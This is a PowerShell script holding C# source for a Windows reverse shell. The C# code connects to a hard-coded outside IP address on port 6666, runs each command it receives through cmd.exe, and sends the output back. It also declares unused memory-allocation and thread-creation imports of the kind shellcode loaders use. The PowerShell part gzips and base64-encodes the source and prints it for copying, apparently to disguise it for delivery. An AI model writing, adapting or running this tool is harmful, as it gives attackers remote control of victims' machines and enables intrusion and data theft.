$csharpCode = @"
using System;
using System.Net.Sockets;
using System.Text;
using System.IO;
using System.Diagnostics;
using System.Runtime.InteropServices; 

namespace Rev { 
    public class Program { 
        
        [DllImport("kernel32.dll")]
        public static extern IntPtr VirtualAlloc(IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);
        
        [DllImport("kernel32.dll")]
        public static extern IntPtr CreateThread(IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);

        [DllImport("kernel32.dll")]
        public static extern bool VirtualProtect(IntPtr lpAddress, uint dwSize, uint flNewProtect, out uint lpflOldProtect);

        public static void Main(string[] args) {
            try {
                using (TcpClient client = new TcpClient("82.115.7.144", 6666)) {
                    using (Stream stream = client.GetStream()) {
                        StreamReader reader = new StreamReader(stream);
                        StreamWriter writer = new StreamWriter(stream) { AutoFlush = true };
                        while(true) {
                            writer.Write("> ");
                            string cmd = reader.ReadLine();
                            if (string.IsNullOrEmpty(cmd)) break;
          
                            try {
                                Process p = new Process();
                                p.StartInfo.FileName = "cmd.exe";
                                p.StartInfo.Arguments = "/c " + cmd;
                                p.StartInfo.UseShellExecute = false;
                                p.StartInfo.RedirectStandardOutput = true;
                                p.StartInfo.RedirectStandardError = true;
                                p.Start();

                                using (MemoryStream ms = new MemoryStream()) {
                                    p.StandardOutput.BaseStream.CopyTo(ms);
                                    p.StandardError.BaseStream.CopyTo(ms);
                                    p.WaitForExit();
                                    byte[] buffer = ms.ToArray();
                                    stream.Write(buffer, 0, buffer.Length);
                                    stream.Write(Encoding.ASCII.GetBytes("\n"), 0, 1); 
                                }
                            } catch (Exception e) {
                                writer.WriteLine("Error: " + e.Message);
                            }
                        }
                    }
                }
            } catch { }
        } 
    } 
}

"@

$ms = New-Object System.IO.MemoryStream
$cs = New-Object System.IO.Compression.GZipStream($ms, [System.IO.Compression.CompressionMode]::Compress)
$sw = New-Object System.IO.StreamWriter($cs)
$sw.Write($csharpCode)
$sw.Flush() 
$sw.Dispose()
$cs.Dispose()

$compressed = [Convert]::ToBase64String($ms.ToArray())
Write-Host "COPY"
Write-Host $compressed
